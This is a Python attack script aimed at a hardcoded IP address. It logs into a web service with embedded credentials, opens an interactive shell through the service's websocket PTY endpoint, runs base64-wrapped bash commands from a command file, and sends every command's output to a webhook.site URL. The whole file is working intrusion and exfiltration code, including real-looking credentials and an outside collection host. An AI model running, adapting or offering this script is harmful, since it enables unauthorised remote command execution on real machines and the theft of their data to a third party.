import socket, json, time, datetime, os, urllib.request, base64, re, uuid
TARGET=os.environ.get('TARGET_IP','4.240.92.88'); PORT=9000
OUTDIR=os.environ.get('OUTDIR','i25279_out4'); os.makedirs(OUTDIR,exist_ok=True)
CMDFILE=os.environ.get('CMDFILE','i25279/commands.json')
SINK=os.environ.get('SINK_UUID','')
OUT={'intent':'i25279','phase':'generic_shell','checked_at':datetime.datetime.utcnow().isoformat()+'Z','errors':[],'shell':{},'summary':{}}
def jsave(): json.dump(OUT,open(OUTDIR+'/i25279_shell_full.json','w'),indent=1,default=str)
def save_text(n,t):
    try: open(os.path.join(OUTDIR,n),'w').write(t if isinstance(t,str) else json.dumps(t,indent=1,default=str))
    except Exception as e: OUT['errors'].append('save:'+n+repr(e))
def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        if len(data)>750000: data=json.dumps({'tag':tag,'head':json.dumps(d,default=str)[:700000]}).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,headers={'Content-Type':'application/json','User-Agent':'artex-i25279-shell'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e: OUT['errors'].append('sink:'+repr(e))
def http(port,method,path,body=None,headers=None,timeout=30,maxread=20000000):
    try:
        s=socket.create_connection((TARGET,port),timeout=timeout)
        hdr={'Host':'%s:%d'%(TARGET,port),'User-Agent':'artex-i25279/4.0','Accept':'*/*','Connection':'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body,str): body=body.encode()
            hdr.setdefault('Content-Type','application/json'); hdr['Content-Length']=str(len(body))
        req=('%s %s HTTP/1.1\r\n'%(method,path))+'\r\n'.join('%s: %s'%(k,v) for k,v in hdr.items())+'\r\n\r\n'
        s.sendall(req.encode()+(body or b'')); s.settimeout(40); chunks=[]; total=0
        while total<maxread:
            c=s.recv(65536)
            if not c: break
            chunks.append(c); total+=len(c)
        s.close(); raw=b''.join(chunks); head,_,rb=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        return {'status':lines[0] if lines else '','body':rb[:maxread].decode('utf-8',errors='replace')}
    except Exception as e: return {'err':repr(e)}
def login():
    pk=http(PORT,'GET','/api/crypto/public_key'); pub=None
    try: pub=json.loads(pk.get('body') or '{}').get('public_key')
    except: pass
    tok=None
    if pub:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import padding
        key=serialization.load_pem_public_key(pub.encode())
        enc=key.encrypt(json.dumps({'name':'infyu','password':'Infyu@123'}).encode(),padding.PKCS1v15())
        r=http(PORT,'POST','/api/login',json.dumps({'encrypted_params':base64.b64encode(enc).decode()}))
        try: tok=json.loads(r.get('body') or '{}').get('token')
        except: pass
    return tok
TOK=login()
if not TOK:
    OUT['summary']={'login':'FAILED'}; jsave(); post_sink(OUT,'loginfail'); print('no token'); raise SystemExit(1)
import websocket
def shell_session(commands,timeout_each=150):
    url='ws://%s:%d/api/pty?token=%s'%(TARGET,PORT,base64.b64encode(TOK.encode()).decode())
    ws=websocket.create_connection(url,timeout=25,origin='http://%s:%d'%(TARGET,PORT)); ws.settimeout(2)
    def drain(t=2.0):
        end=time.time()+t; buf=''
        while time.time()<end:
            try:
                d=ws.recv()
                if not d: break
                buf+=d
            except: break
        return buf
    OUT['shell']['initial']=drain(3)[-800:]
    ws.send(json.dumps({'Type':1,'Data':"stty -echo; PS1='PROMPT> '\n"})); OUT['shell']['setup']=drain(3)[-800:]
    results={}
    for label,cmd in commands:
        marker='__DONE_%s__'%uuid.uuid4().hex[:10]
        b64=base64.b64encode(cmd.encode()).decode()
        wrapped="echo %s | base64 -d | bash 2>&1; echo %s\n"%(b64,marker)
        ws.send(json.dumps({'Type':1,'Data':wrapped}))
        end=time.time()+timeout_each; buf=''
        while time.time()<end:
            try:
                d=ws.recv()
                if not d: break
                buf+=d
                if marker in buf: break
            except: continue
        idx=buf.find(marker)
        if idx>=0: buf=buf[:idx]
        buf=re.sub(r'\x1b\[[0-9;?]*[A-Za-z]','',buf).replace('\r','')
        results[label]=buf; save_text('host_'+label+'.txt',buf)
        OUT['shell']['results']=results
        jsave()
    try: ws.close()
    except: pass
    return results
spec=json.load(open(CMDFILE))
cmds=[tuple(x) for x in spec.get('commands',[])]
OUT['summary']['cmd_count']=len(cmds)
res=shell_session(cmds)
OUT['shell'].update({k:v[:80000] for k,v in res.items()}); OUT['summary']['labels']=list(res.keys()); jsave()
for k,v in res.items(): post_sink({'phase':'host','label':k,'output':v[:60000]},'host_'+k)
post_sink({'phase':'done','summary':OUT['summary']},'done')
print(json.dumps({'summary':OUT['summary'],'errors':OUT['errors'][:10]},indent=1,default=str)[:12000])